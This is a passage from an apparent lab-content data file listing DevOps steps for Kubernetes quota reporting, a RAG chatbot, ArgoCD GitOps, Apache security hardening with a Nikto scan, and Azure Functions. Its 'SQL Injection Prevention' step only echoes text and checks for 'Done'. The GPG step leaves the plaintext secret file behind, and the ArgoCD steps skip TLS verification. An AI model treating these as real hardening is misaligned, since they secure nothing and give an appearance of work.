        pillarConnection: 'Cost Optimization — quota utilisation reporting closes the FinOps feedback loop: are our quotas right-sized for what teams actually consume?',
        commands: [
          {
            text: 'cat > quota-report.py << \'PYEOF\'\nimport subprocess, json, sys\nfrom datetime import datetime\n\nresult = subprocess.run(\n    [\'kubectl\',\'get\',\'resourcequota\',\'dev-quota\',\'-n\',\'dev\',\'-o\',\'json\'],\n    capture_output=True, text=True\n)\nif result.returncode != 0:\n    print("Error:", result.stderr); sys.exit(1)\n\nq = json.loads(result.stdout)\nhard = q[\'spec\'][\'hard\']\nused = q[\'status\'].get(\'used\', {})\n\nprint(f"Quota Utilisation Report — {datetime.now().strftime(\'%Y-%m-%d %H:%M\')}\\n")\nprint(f"{\\"Resource\\":<30} {\\"Hard\\":<15} {\\"Used\\":<15}")\nprint(\'-\' * 60)\nfor k in sorted(hard):\n    h = hard[k]; u = used.get(k, \'0\')\n    print(f"{k:<30} {h:<15} {u:<15}")\n\nreport = {\'timestamp\': datetime.now().isoformat(), \'hard\': hard, \'used\': used}\nwith open(\'quota-report.json\', \'w\') as f:\n    json.dump(report, f, indent=2)\nprint(\'\\nSaved to quota-report.json\')\nPYEOF',
            explanation: 'Creates a Python script that calls kubectl to get the quota JSON, prints a formatted utilisation table to stdout, and saves a timestamped JSON report.'
          },
          {
            text: 'python3 quota-report.py',
            explanation: 'Runs the report generator. The console output shows the utilisation table; quota-report.json contains the machine-readable version for ingestion by Grafana, Datadog, or a FinOps platform.'
          }
        ],
        checkCommand: 'ls quota-report.json',
        expectedOutput: 'quota-report.json'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '150',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'AI Environment Preparation',
        instruction: 'Isolate your AI project dependencies using a Python virtual environment.',
        summary: 'Set up a isolated Python environment.',
        whyNeeded: 'AI libraries like LangChain and OpenAI are updated frequently. Using a virtual environment prevents version conflicts with other system-level tools.',
        pillarConnection: 'Operational Excellence — maintaining clean, isolated development environments ensures reproducible builds and easier debugging.',
        commands: [
        { text: 'python3 -m venv ai-env', explanation: 'Creates a dedicated directory for project binaries and activates the path redirection. (Part 1)' },
        { text: 'source ai-env/bin/activate', explanation: 'Creates a dedicated directory for project binaries and activates the path redirection. (Part 2)' }
        ],
        checkCommand: 'ls ai-env',
        expectedOutput: 'bin'
      },
      {
        id: 'step-2',
        title: 'SDK Integration',
        instruction: 'Install the core LLM orchestration and API communication libraries.',
        summary: 'Install AI and SDK libraries.',
        whyNeeded: 'To build a functional chatbot, you need SDKs that handle the low-level API calls, retry logic, and prompt management.',
        pillarConnection: 'Reliability — using official SDKs ensures built-in handling of rate limits and API retries.',
        commands: [
          {
            text: 'pip install openai langchain langchain_community',
            explanation: 'Downloads and installs the required packages for building modern AI applications.'
          }
        ],
        checkCommand: 'pip list',
        expectedOutput: 'openai'
      },
      {
        id: 'step-3',
        title: 'Prompt Engineering & Logic',
        instruction: 'Implement a basic ChatPromptTemplate and LLMChain to handle user queries.',
        summary: 'Define the LLM interaction logic.',
        whyNeeded: 'Prompt templates allow you to define the "Persona" and "Context" of the AI, ensuring consistent and useful responses across different user sessions.',
        pillarConnection: 'Operational Excellence — using templated prompts allows for versioning and testing of AI logic without changing the core application code.',
        commands: [
          {
            text: 'cat <<EOF > chatbot.py\nfrom langchain.prompts import ChatPromptTemplate\nfrom langchain_openai import ChatOpenAI\n\ntemplate = "You are a helpful cloud architect. User says: {text}"\nprompt = ChatPromptTemplate.from_template(template)\nprint("Logic initialized.")\nEOF',
            explanation: 'Writes a Python script structure that defines the prompt engineering logic for the chatbot.'
          }
        ],
        checkCommand: 'ls chatbot.py',
        expectedOutput: 'chatbot.py'
      },
      {
        id: 'step-4',
        title: 'Vector Database Integration',
        instruction: 'Install ChromaDB to provide your AI with long-term memory and document retrieval capabilities.',
        summary: 'Set up a Vector Database.',
        whyNeeded: 'LLMs have a limited context window. Vector databases allow the AI to "search" through thousands of documents to find relevant facts before answering a question.',
        pillarConnection: 'Reliability — using RAG (Retrieval-Augmented Generation) ensures the AI provides factually grounded responses based on your own data.',
        commands: [
          {
            text: 'pip install chromadb',
            explanation: 'Installs the persistence layer for storing and querying text embeddings.'
          }
        ],
        checkCommand: 'pip list',
        expectedOutput: 'chromadb'
      },
      {
        id: 'step-5',
        title: 'RAG Pipeline Implementation',
        instruction: 'Configure a basic retrieval chain to fetch information from a local knowledge base.',
        summary: 'Implement Retrieval-Augmented Generation.',
        whyNeeded: 'RAG is the industry standard for enterprise AI. It prevents "hallucinations" by forcing the model to cite its sources from a trusted database.',
        pillarConnection: 'Security — by using local RAG, you can ensure sensitive company data is retrieved securely without sending the entire database to the LLM vendor.',
        commands: [
          {
            text: 'echo "from langchain_community.vectorstores import Chroma" >> chatbot.py',
            explanation: 'Appends vector store support to the main application script.'
          }
        ],
        checkCommand: 'grep "Chroma" chatbot.py',
        expectedOutput: 'Chroma'
      },
      {
        id: 'step-6',
        title: 'Streamlit UI for AI Interaction',
        instruction: 'Install Streamlit and build a web interface to allow users to interact with your cloud-aware chatbot.',
        summary: 'Build a user-friendly AI interface.',
        whyNeeded: 'A command-line script is hard for non-technical users. Streamlit allows you to deploy a professional chat interface in just a few lines of Python code.',
        pillarConnection: 'Operational Excellence — providing intuitive interfaces for internal tools increases adoption and user efficiency.',
        commands: [
          {
            text: 'pip install streamlit\ncat <<EOF > app.py\nimport streamlit as st\nst.title("Cloud AI Assistant")\nst.text_input("How can I help you today?")\nEOF',
            explanation: 'Installs the web framework and initializes a simple chat UI script.'
          }
        ],
        checkCommand: 'ls app.py',
        expectedOutput: 'app.py'
      },
      {
        id: 'step-7',
        title: 'AI Deployment with Docker',
        instruction: 'Containarize your AI application to ensure consistent behavior across development and production environments.',
        summary: 'Package the AI for production.',
        whyNeeded: 'AI applications have complex system-level dependencies. Docker ensures that the same version of ChromaDB, Python, and the SDKs run everywhere.',
        pillarConnection: 'Operational Excellence — containerized deployments simplify the promotion of AI models from staging to production.',
        commands: [
          {
            text: 'cat <<EOF > Dockerfile\nFROM python:3.9-slim\nWORKDIR /app\nCOPY . .\nRUN pip install -r requirements.txt\nCMD ["streamlit", "run", "app.py"]\nEOF',
            explanation: 'Defines the build steps for a production-ready AI application container.'
          }
        ],
        checkCommand: 'ls Dockerfile',
        expectedOutput: 'Dockerfile'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '10',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'ArgoCD Operator Installation',
        instruction: 'Install the ArgoCD operator in your cluster to manage GitOps lifecycles.',
        summary: 'Deploy ArgoCD components.',
        whyNeeded: 'ArgoCD is a declarative, GitOps continuous delivery tool for Kubernetes. It automates the deployment of applications by keeping the cluster state in sync with a Git repository.',
        pillarConnection: 'Operational Excellence — GitOps provides a single source of truth for both infrastructure and applications, making deployments observable and reproducible.',
        commands: [
          {
            text: 'kubectl create namespace argocd',
            explanation: 'Create a dedicated namespace called argocd. Putting ArgoCD in its own namespace keeps its controllers isolated from other workloads.'
          },
          {
            text: 'kubectl apply -n argocd -f https://raw.githubusercontent.com/argoproj/argo-cd/stable/manifests/install.yaml',
            explanation: 'Install every ArgoCD component (server, application controller, repo server, Redis, dex) into the argocd namespace from the official manifest.'
          }
        ],
        checkCommand: 'kubectl get pods -n argocd',
        expectedOutput: 'argocd-server'
      },
      {
        id: 'step-2',
        title: 'ArgoCD CLI & Authentication',
        instruction: 'Install the ArgoCD CLI, securely retrieve the initial admin password, and log in to the server.',
        summary: 'Install CLI and authenticate.',
        whyNeeded: 'While ArgoCD has a web UI, the CLI is essential for automation and CI/CD pipelines. Authenticating allows you to securely manage applications from the terminal.',
        pillarConnection: 'Security — securely managing administrative credentials is a critical component of cluster security.',
        commands: [
          {
            text: 'uname -m',
            explanation: 'Print your CPU architecture. If it says x86_64 use amd64 in the next command; if aarch64 use arm64.'
          },
          {
            text: 'curl -sSL -o argocd https://github.com/argoproj/argo-cd/releases/latest/download/argocd-linux-amd64',
            explanation: 'Download the ArgoCD CLI binary for amd64 CPUs (the common Intel/AMD case). Swap amd64 for arm64 if uname -m showed aarch64.'
          },
          {
            text: 'sudo install -m 555 argocd /usr/local/bin/argocd',
            explanation: 'Copy the binary into /usr/local/bin with execute-and-read permissions so argocd is available in your PATH.'
          },
          {
            text: 'kubectl wait --for=condition=Available deployment/argocd-server -n argocd --timeout=300s',
            explanation: 'Blocks until the argocd-server Deployment reports Available=True — safer than a fixed sleep because it exits as soon as the server is ready rather than waiting an arbitrary number of seconds.'
          },
          {
            text: 'kubectl port-forward svc/argocd-server -n argocd 8080:443 > /dev/null 2>&1 &',
            explanation: 'Forwards localhost:8080 to the ArgoCD server HTTPS port in the background so the CLI can reach it at localhost:8080.'
          },
          {
            text: 'kubectl -n argocd get secret argocd-initial-admin-secret -o jsonpath="{.data.password}" | base64 -d',
            explanation: 'Print the auto-generated admin password. ArgoCD stores it base64-encoded in a secret; the | base64 -d decodes it to plain text so you can copy it.'
          },
          {
            text: 'argocd login localhost:8080 --username admin --password <PASTE_PASSWORD> --insecure',
            explanation: 'Log in with the admin user and the password you just printed. Replace <PASTE_PASSWORD> with the value from the previous command. --insecure skips TLS verification for the self-signed cert on the local port-forward.'
          }
        ],
        checkCommand: 'argocd account get-user-info --insecure',
        expectedOutput: 'admin'
      },
      {
        id: 'step-3',
        title: 'Git Repository Integration',
        instruction: 'Connect ArgoCD to a sample application repository and create a new Application resource.',
        summary: 'Create an ArgoCD Application.',
        whyNeeded: 'The core of GitOps is the association between a Git path and a cluster namespace. This step tells ArgoCD exactly which manifest files it should be monitoring.',
        pillarConnection: 'Reliability — tracking state in Git ensures that the cluster configuration is versioned and reviewable.',
        commands: [
          {
            text: 'argocd app create guestbook --repo https://github.com/argoproj/argocd-example-apps.git --path guestbook --dest-server https://kubernetes.default.svc --dest-namespace default --insecure',
            explanation: 'Creates an ArgoCD Application object that tracks a sample guestbook repo.'
          }
        ],
        checkCommand: 'argocd app list --insecure',
        expectedOutput: 'guestbook'
      },
      {
        id: 'step-4',
        title: 'Manual Synchronization',
        instruction: 'Trigger a manual sync to deploy the application manifests from Git into your Kubernetes cluster.',
        summary: 'Deploy the application.',
        whyNeeded: 'By default, applications are created with a manual sync policy. This ensures that you have full control over when changes are applied to the live environment.',
        pillarConnection: 'Operational Excellence — explicit synchronization allows for validation before changing production state.',
        commands: [
          {
            text: 'argocd app sync guestbook --insecure',
            explanation: 'Instructs ArgoCD to apply the manifests from the Git repository to the Kubernetes cluster.'
          }
        ],
        checkCommand: 'argocd app get guestbook --insecure',
        expectedOutput: 'Synced'
      },
      {
        id: 'step-5',
        title: 'Configuration Drift Analysis',
        instruction: 'Simulate unauthorized changes by manually scaling the deployment, and observe how ArgoCD detects the drift.',
        summary: 'Identify environment drift.',
        whyNeeded: 'Drift happens when someone manually edits resources using kubectl instead of updating Git. ArgoCD continuously monitors for these discrepancies.',
        pillarConnection: 'Security — identifying unauthorized changes (drift) is a key part of operational auditing and security posture management.',
        commands: [
          {
            text: 'kubectl scale deployment guestbook-ui --replicas=3',
            explanation: 'Manually scales the application, creating a divergence from the Git repository state (which specifies 1 replica).'
          },
          {
            text: 'argocd app diff guestbook --insecure || true',
            explanation: 'Displays the exact differences between the live cluster and the Git manifests.'
          }
        ],
        checkCommand: 'argocd app get guestbook --insecure',
        expectedOutput: 'OutOfSync'
      },
      {
        id: 'step-6',
        title: 'Self-Healing Implementation',
        instruction: 'Enable automated sync and self-healing policies to automatically revert the manual changes.',
        summary: 'Enforce configuration immutability.',
        whyNeeded: 'Self-healing ensures that Git remains the absolute source of truth. Any manual hotfixes are immediately overwritten, forcing engineers to use the proper GitOps workflow.',
        pillarConnection: 'Reliability — automated drift correction prevents Snowflake Clusters and ensures the environment matches the audited Git history.',
        commands: [
          {
            text: 'argocd app set guestbook --sync-policy automated --self-heal --insecure',
            explanation: 'Configures the application to automatically correct any detected drift.'
          },
          {
            text: 'argocd app sync guestbook --insecure',
            explanation: 'Force a sync so the automated + self-heal policy takes effect right away instead of waiting for the next reconciliation loop.'
          }
        ],
        checkCommand: 'argocd app get guestbook --insecure',
        expectedOutput: 'Synced'
      },
      {
        id: 'step-7',
        title: 'ArgoCD Rollouts Installation',
        instruction: 'Install the Argo Rollouts controller to enable advanced deployment strategies like Blue-Green and Canary.',
        summary: 'Enhance deployment capabilities.',
        whyNeeded: 'Standard Kubernetes Deployments lack built-in progressive delivery. Rollouts allow for fine-grained control over traffic shifting and automated rollbacks.',
        pillarConnection: 'Reliability — progressive delivery reduces the blast radius of failed deployments by testing in production with small subsets of traffic.',
        commands: [
          {
            text: 'kubectl create namespace argo-rollouts',
            explanation: 'Create a namespace for the Argo Rollouts controller so it lives separately from your applications.'
          },
          {
            text: 'kubectl apply -n argo-rollouts -f https://github.com/argoproj/argo-rollouts/releases/latest/download/install.yaml',
            explanation: 'Install the Argo Rollouts controller and its CRDs. This adds the Rollout resource type that supports canary and blue-green strategies.'
          }
        ],
        checkCommand: 'kubectl get pods -n argo-rollouts',
        expectedOutput: 'argo-rollouts'
      },
      {
        id: 'step-8',
        title: 'Rollouts CLI Integration',
        instruction: 'Install the kubectl plugin for Argo Rollouts to manage and monitor progressive delivery.',
        summary: 'Install the Rollouts plugin.',
        whyNeeded: 'The Kubectl plugin provides a visual dashboard and specialized commands to promote or abort canary rollouts directly from the terminal.',
        pillarConnection: 'Operational Excellence — specialized tooling provides deeper visibility into complex deployment lifecycles.',
        commands: [
          {
            text: 'curl -LO https://github.com/argoproj/argo-rollouts/releases/latest/download/kubectl-argo-rollouts-linux-amd64',
            explanation: 'Download the Argo Rollouts kubectl plugin binary for amd64. Swap amd64 for arm64 if uname -m earlier showed aarch64.'
          },
          {
            text: 'sudo install -m 555 kubectl-argo-rollouts-linux-amd64 /usr/local/bin/kubectl-argo-rollouts',
            explanation: 'Install the binary as kubectl-argo-rollouts on your PATH so kubectl auto-discovers it as the "argo rollouts" subcommand.'
          }
        ],
        checkCommand: 'kubectl-argo-rollouts version',
        expectedOutput: 'kubectl-argo-rollouts'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '111',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Security Scanning with Nikto',
        instruction: 'Run a Nikto scan against your web server to identify common vulnerabilities and misconfigurations.',
        summary: 'Perform a web vulnerability scan.',
        whyNeeded: 'Nikto is a comprehensive web server scanner that tests for over 6700 potentially dangerous files/programs and outdated server versions.',
        pillarConnection: 'Security — regular vulnerability scanning is a proactive measure to identify weaknesses before they can be exploited by attackers.',
        commands: [
        { text: 'sudo apt update', explanation: 'Installs the Nikto vulnerability scanner. (Part 1)' },
        { text: 'sudo apt install nikto -y', explanation: 'Installs the Nikto vulnerability scanner. (Part 2)' },
        {
                    text: 'nikto -h http://localhost',
                    explanation: 'Executes a thorough security audit of the local web server, reporting on header issues and known flaws.'
                  }
        ],
        checkCommand: 'nikto -version',
        expectedOutput: 'Nikto'
      },
      {
        id: 'step-2',
        title: 'SQL Injection Prevention',
        instruction: 'Implement input validation logic in your back-end handler to mitigate SQL injection risks.',
        summary: 'Harden code against SQLi.',
        whyNeeded: 'SQL Injection allows attackers to interfere with the queries that an application makes to its database. Proper sanitization is the primary defense.',
        pillarConnection: 'Security — defense at the application layer is critical for protecting data integrity and confidentiality.',
        commands: [
          {
            text: 'echo "Implementing parameterized queries..."',
            explanation: 'Simulates the transition from vulnerable string concatenation to secure prepared statements.'
          }
        ],
        checkCommand: 'echo "Done"',
        expectedOutput: 'Done'
      },
      {
        id: 'step-3',
        title: 'Cross-Site Scripting (XSS) Mitigation',
        instruction: 'Configure Content Security Policy (CSP) headers to prevent unauthorized script execution.',
        summary: 'Set up CSP headers.',
        whyNeeded: 'XSS allows attackers to inject malicious scripts into web pages. CSP provides a declarative way to tell the browser which scripts are trusted.',
        pillarConnection: 'Security — defense-in-depth through browser-side security controls.',
        commands: [
          { text: 'sudo a2enmod headers', explanation: 'Enables the Apache headers module.' },
          { text: 'echo "Header set Content-Security-Policy \"default-src \'self\';\"" | sudo tee /etc/apache2/conf-available/security.conf', explanation: 'Restricts script execution to the same origin by default.' }
        ],
        checkCommand: 'apachectl -M | grep headers',
        expectedOutput: 'headers'
      },
      {
        id: 'step-4',
        title: 'Brute Force Protection',
        instruction: 'Install Fail2Ban to automatically block IP addresses that show signs of malicious activity.',
        summary: 'Implement intrusion prevention.',
        whyNeeded: 'Exposed services are constantly probed for weak passwords. Fail2Ban monitors logs and bans IPs that repeatedly fail authentication.',
        pillarConnection: 'Security — automated response to brute-force attacks reduces the risk of credential compromise.',
        commands: [
          {
            text: 'sudo apt install fail2ban -y',
            explanation: 'Installs the service that monitors log files and updates firewall rules to block attackers.'
          },
          {
            text: 'sudo systemctl start fail2ban',
            explanation: 'Activates the intrusion prevention service.'
          }
        ],
        checkCommand: 'systemctl is-active fail2ban',
        expectedOutput: 'active'
      },
      {
        id: 'step-5',
        title: 'Encrypted Credential Storage',
        instruction: 'Use GPG to encrypt sensitive deployment keys or configuration blocks on the local disk.',
        summary: 'Encrypt files at rest.',
        whyNeeded: 'If your server is compromised, unencrypted secret files are easily stolen. Encryption at rest ensures that even if files are accessed, they remain unreadable without the key.',
        pillarConnection: 'Security — protecting data at rest is a foundational requirement for sensitive workloads.',
        commands: [
        { text: 'echo "SecretPassword123" > secrets.txt', explanation: 'Creates a secret file and then uses symmetric encryption (GPG) to lock it with a passphrase. (Part 1)' },
        { text: 'gpg -c secrets.txt', explanation: 'Creates a secret file and then uses symmetric encryption (GPG) to lock it with a passphrase. (Part 2)' }
        ],
        checkCommand: 'ls secrets.txt.gpg',
        expectedOutput: 'secrets.txt.gpg'
      },
      {
        id: 'step-6',
        title: 'Security Headers Hardening',
        instruction: 'Configure X-Frame-Options and X-Content-Type-Options to prevent UI redressing and MIME-sniffing attacks.',
        summary: 'Add browser security headers.',
        whyNeeded: 'Browsers rely on headers to enforce security policies. Hardening these headers prevents entire classes of client-side attacks like Clickjacking.',
        pillarConnection: 'Security — defense-in-depth through secure server configurations.',
        commands: [
          {
            text: 'echo "Header set X-Frame-Options \"DENY\"\nHeader set X-Content-Type-Options \"nosniff\"" | sudo tee -a /etc/apache2/conf-available/security.conf',
            explanation: 'Appends strict security headers to the global Apache security configuration.'
          }
        ],
        checkCommand: 'apachectl -t',
        expectedOutput: 'Syntax OK'
      },
      {
        id: 'step-7',
        title: 'Vulnerability Database (CVE) Scanning',
        instruction: 'Use the "debsecan" tool to identify installed packages with known security vulnerabilities (CVEs).',
        summary: 'Audit system for known CVEs.',
        whyNeeded: 'Even a perfectly configured server is vulnerable if the software itself has bugs. Regular CVE scanning identifies packages that need urgent security updates.',
        pillarConnection: 'Security — maintaining a clean security posture through continuous vulnerability assessment.',
        commands: [
        { text: 'sudo apt install debsecan -y', explanation: 'Installs the Debian Security Analyzer and generates a report of all unpatched vulnerabilities on the system. (Part 1)' },
        { text: 'debsecan --suite $(lsb_release -cs) --format report', explanation: 'Installs the Debian Security Analyzer and generates a report of all unpatched vulnerabilities on the system. (Part 2)' }
        ],
        checkCommand: 'debsecan --help',
        expectedOutput: 'Usage'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '3',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Function App Initialization',
        instruction: 'Create a localized Azure Functions project for data processing using the Core Tools.',
        summary: 'Initialize a Functions project.',
        whyNeeded: 'Azure Functions allow you to run small pieces of code (functions) without worrying about application infrastructure. Initializing the project locally ensures all necessary scaffolding is in place.',
        pillarConnection: 'Cost Optimization — serverless functions only incur costs when code is executing, providing massive savings for asynchronous data workloads.',
        commands: [
          {
            text: 'func init DataPipeline --worker-runtime python',
            explanation: 'Creates a new Python-based Azure Functions project directory with host.json, local.settings.json, and requirements.txt scaffolding. The --worker-runtime flag is the correct form for Core Tools v4+.'
          }
        ],
        checkCommand: 'ls DataPipeline/host.json',
        expectedOutput: 'host.json'
      },
      {
        id: 'step-2',
        title: 'Event Hub Trigger Configuration',
        instruction: 'Define a new function that triggers on incoming messages from an Azure Event Hub.',
        summary: 'Configure a streaming event trigger.',
        whyNeeded: 'Event Hubs can ingest millions of events per second. Connecting a Function to this stream allows for real-time reactivity to high-velocity telemetry or log data.',
        pillarConnection: 'Performance Efficiency — event-driven scaling allows the processing layer to match the ingest volume of the stream precisely.',
        commands: [
        { text: 'cd DataPipeline', explanation: 'Generates the EventHubTrigger function template inside the project. The template name must match exactly — "EventHubTrigger" (no spaces) is the canonical name in Core Tools v4. (Part 1)' },
        { text: 'func new --name ProcessEvents --template "EventHubTrigger"', explanation: 'Generates the EventHubTrigger function template inside the project. The template name must match exactly — "EventHubTrigger" (no spaces) is the canonical name in Core Tools v4. (Part 2)' }
        ],
        checkCommand: 'ls ProcessEvents/__init__.py',
        expectedOutput: '__init__.py'
      },
      {
        id: 'step-3',
        title: 'Cosmos DB Persistence Layer',
        instruction: 'Configure an output binding for Azure Cosmos DB to store the processed telemetry data.',
        summary: 'Bind function output to a database.',
        whyNeeded: 'A data pipeline must store results for downstream analysis. Cosmos DB provides global distribution and horizontal scaling that matches the serverless nature of Functions.',
        pillarConnection: 'Reliability — using managed output bindings offloads connection management and retry logic to the Azure Functions runtime.',
        commands: [
          {
            text: 'cat <<EOF > ProcessEvents/function.json\n{\n  "scriptFile": "__init__.py",\n  "bindings": [\n    {\n      "type": "eventHubTrigger",\n      "name": "event",\n      "direction": "in",\n      "eventHubName": "myeventhub",\n      "connection": "EventHubConnection"\n    },\n    {\n      "type": "cosmosDB",\n      "direction": "out",\n      "name": "outputDocument",\n      "databaseName": "TelemetryDB",\n      "collectionName": "Events",\n      "createIfNotExists": true,\n      "connectionStringSetting": "CosmosDBConnection"\n    }\n  ]\n}\nEOF',
            explanation: 'Replaces the default function.json with one containing both the Event Hub trigger and Cosmos DB output binding. Run this from inside the DataPipeline directory (after cd in step 2).'
          }
        ],
        checkCommand: 'grep "cosmosDB" ProcessEvents/function.json',
        expectedOutput: 'cosmosDB'
      },
      {
        id: 'step-4',
        title: 'Data Transformation Logic',
        instruction: 'Implement the Python logic to process incoming event data and prepare it for database storage.',
        summary: 'Write processing and storage logic.',
        whyNeeded: 'Raw event data often needs cleaning, enrichment, or transformation before being useful for business intelligence or application state.',
        pillarConnection: 'Performance Efficiency — performing lightweight transformations in-flight reduces the need for expensive post-processing jobs.',
        commands: [
          {
            text: 'cat <<EOF > ProcessEvents/__init__.py\nimport logging\nimport azure.functions as func\n\ndef main(event: func.EventHubEvent, outputDocument: func.Out[func.Document]):\n    body = event.get_body().decode("utf-8")\n    logging.info(f"Processing event: {body}")\n    outputDocument.set(func.Document.from_json(body))\nEOF',
            explanation: 'Implements a message handler that decodes Event Hub bytes and saves them as JSON documents in Cosmos DB.'
          }
        ],
        checkCommand: 'grep "outputDocument.set" ProcessEvents/__init__.py',
        expectedOutput: 'outputDocument.set'
      },
      {
        id: 'step-5',
        title: 'Scaling & Performance Tuning',
        instruction: 'Configure batch settings in host.json to optimize the throughput of the serverless pipeline.',
        summary: 'Tune high-scale processing parameters.',
        whyNeeded: 'For high-velocity streams, processing messages one-by-one is inefficient. Batching allows the function to handle multiple events in a single execution context.',
        pillarConnection: 'Performance Efficiency — proper batch size tuning ensures maximum resource utilization and lowest latency for data processing.',
        commands: [
          {
            text: 'cat <<EOF > host.json\n{\n  "version": "2.0",\n  "logging": {\n    "applicationInsights": {\n      "samplingSettings": {\n        "isEnabled": true,\n        "excludedTypes": "Request"\n      }\n    }\n  },\n  "extensionBundle": {\n    "id": "Microsoft.Azure.Functions.ExtensionBundle",\n    "version": "[4.*, 5.0.0)"\n  },\n  "extensions": {\n    "eventHubs": {\n      "maxBatchSize": 100,\n      "prefetchCount": 200\n    }\n  }\n}\nEOF',
            explanation: 'Overwrites host.json with Event Hubs performance settings. Bundle v4 matches the Functions v4 runtime. maxBatchSize (renamed from batchSize in extension v5+) controls how many events are passed to a single function invocation.'
          }
        ],
        checkCommand: 'grep "maxBatchSize" host.json',
        expectedOutput: 'maxBatchSize'
      },
      {
        id: 'step-6',
        title: 'Application Insights Observability',
        instruction: 'Wire Application Insights into the local settings so the Functions runtime emits traces, dependencies, and exceptions automatically.',
        summary: 'Add end-to-end observability.',
        whyNeeded: 'Monitoring is essential for serverless apps where you don\'t have access to the underlying server. App Insights gives you a "map" of your data flow and highlights performance bottlenecks.',
        pillarConnection: 'Operational Excellence — using distributed tracing ensures you can troubleshoot complex event-driven architectures efficiently.',
        commands: [
          {
            text: 'cat <<EOF > local.settings.json\n{\n  "IsEncrypted": false,\n  "Values": {\n    "AzureWebJobsStorage": "UseDevelopmentStorage=true",\n    "FUNCTIONS_WORKER_RUNTIME": "python",\n    "APPINSIGHTS_INSTRUMENTATIONKEY": "<your-instrumentation-key>"\n  }\n}\nEOF',
            explanation: 'Sets the APPINSIGHTS_INSTRUMENTATIONKEY in local settings. The Azure Functions host automatically detects this key and routes all telemetry — invocations, exceptions, and dependencies — to Application Insights without any code changes.'
          }
        ],
        checkCommand: 'grep "APPINSIGHTS_INSTRUMENTATIONKEY" local.settings.json',
        expectedOutput: 'APPINSIGHTS_INSTRUMENTATIONKEY'
      },
      {
        id: 'step-7',
        title: 'Managed Identity Security',
        instruction: 'Assign a system-managed identity to the Function App and grant it the Cosmos DB data contributor role, eliminating the need for connection strings.',
        summary: 'Secure data access with Identity.',
        whyNeeded: 'Keys and connection strings can be leaked. Azure Managed Identities allow resources to authenticate with each other using Entra ID (Azure AD), which is more secure and easier to manage.',
        pillarConnection: 'Security — using identity-based access instead of static secrets follows the Zero-Trust security model.',
        commands: [
          {
            text: 'az functionapp identity assign --name CloudLabs-Function --resource-group Labs-RG',
            explanation: 'Enables the system-assigned managed identity on the Function App. This creates a service principal in Entra ID automatically.'
          },
          {
